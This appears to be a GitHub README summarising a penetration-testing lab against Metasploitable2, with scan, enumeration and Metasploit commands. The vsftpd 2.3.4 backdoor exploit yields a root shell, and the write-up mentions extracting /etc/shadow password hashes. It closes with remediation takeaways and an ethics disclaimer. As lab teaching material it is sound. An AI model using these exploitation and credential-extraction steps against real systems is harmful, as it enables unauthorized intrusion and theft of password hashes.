# Project — Ghost in the Network
### Network Penetration Test

---

## Overview

Black-box network penetration test conducted against Metasploitable2 — an intentionally vulnerable Linux virtual machine — in a fully isolated local lab. Starting from zero network access, the assessment covered host discovery, full port enumeration, SMB enumeration, CVE-based vulnerability research, and exploitation through to full root-level system compromise.

---

## Repo Structure

```
ghost-in-the-network/
├── README.md
├── report/
│   └── GhostInTheNetwork_Report.md
├── writeups/
│   ├── 01_host_discovery_writeup.md
│   ├── 02_port_scanning_writeup.md
│   ├── 03_smb_enumeration_writeup.md
│   ├── 04_vulnerability_research_writeup.md
│   └── 05_exploitation_writeup.md
└── lab-setup/
    └── metasploitable2_setup_guide.md
```

---

## Lab Environment

| Component | Details |
|-----------|---------|
| Attacker | Kali Linux 2022.4 — 192.168.56.102 |
| Target | Metasploitable2 — 192.168.56.101 |
| Target OS | Linux 2.6.24 (Ubuntu 8.04) |
| Network | VirtualBox Host-Only (fully isolated) |

---

## Tools Used

| Tool | Version | Phase |
|------|---------|-------|
| Netdiscover | 0.5.1 | Host Discovery |
| Nmap | 7.93 | Port Scanning & Enumeration |
| enum4linux | 0.9.1 | SMB Enumeration |
| SearchSploit | 2022.4 | Vulnerability Research |
| Metasploit | 6.2 | Exploitation |
| Netcat | 1.10 | Post-Exploitation |
| tshark / Wireshark | 3.6 | Traffic Analysis |

---

## Findings Summary

| ID | Finding | Severity | CVSS |
|----|---------|----------|------|
| F-01 | VSFTPd 2.3.4 Backdoor (CVE-2011-2523) | Critical | 10.0 |
| F-02 | Full Root Shell — System Compromise | Critical | 10.0 |
| F-03 | /etc/shadow Extraction | Critical | 9.1 |
| F-04 | Telnet Plaintext Credential Exposure | High | 8.1 |
| F-05 | SMB Null Sessions — User Enumeration | Medium | 5.3 |
| F-06 | Multiple EOL Services — Unpatched CVEs | High | 7.5 |

Overall Risk: CRITICAL

---

## Attack Chain

```
Discovery      Netdiscover ARP sweep — target at 192.168.56.101
     |
Enumeration    Nmap -p- -sV -sC — vsftpd 2.3.4 on port 21 identified
     |
Research       SearchSploit vsftpd 2.3.4 — CVE-2011-2523 backdoor confirmed
     |
Exploitation   Metasploit vsftpd_234_backdoor — uid=0(root) shell on port 6200
     |
Post-Exploit   cat /etc/shadow — all password hashes extracted
     |
Result         Full system compromise in under 2 minutes from initial access
```

---

## Writeup Highlights

### Phase 1 — Host Discovery
```bash
netdiscover -r 192.168.56.0/24 -i eth0
```
ARP sweep confirmed target at 192.168.56.101.

---

### Phase 2 — Full Port Scan
```bash
nmap -sV -sC -O -p- 192.168.56.101 -oN nmap_full.txt
```
10 open ports discovered. vsftpd 2.3.4 on port 21 immediately flagged — known backdoor.

```bash
nmap -sV -p 21 --script=ftp-vsftpd-backdoor 192.168.56.101
# Result: VULNERABLE (Exploitable) — CVE-2011-2523
```

---

### Phase 3 — SMB Enumeration
```bash
enum4linux -a 192.168.56.101 | tee enum4linux_out.txt
```
Extracted: OS info, usernames (root, msfadmin, postgres), accessible /tmp share — all via unauthenticated null session.

---

### Phase 4 — Vulnerability Research
```bash
searchsploit vsftpd 2.3.4
# vsftpd 2.3.4 - Backdoor Command Execution | unix/remote/17491.rb
```

---

### Phase 5 — Exploitation (CVE-2011-2523)
```bash
msfconsole -q
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.101
run
# [+] uid=0(root) gid=0(root)
# [*] Command shell session 1 opened
```

---

## Key Takeaways

- Patch management is non-negotiable — CVE-2011-2523 is over 10 years old and trivially exploitable
- Never run end-of-life software on any network-accessible system
- Telnet should never be used — replace with SSH always
- SMB null sessions reveal user lists — disable with restrict anonymous = 2 in smb.conf
- Network segmentation limits blast radius even when one service is exploited

---

## Ethics and Legal Disclaimer

All activities in this project were performed exclusively in an isolated local lab environment using Metasploitable2 — software designed for security education. No real systems, networks, or user data were involved at any stage.

This repository contains writeups, methodology documentation, and findings reports only. Working exploit scripts, attack payloads, weaponised tools, and automation code produced during this project are intentionally not published here for ethical and legal reasons.

---

**@kayShahbaaz (kayn0x)**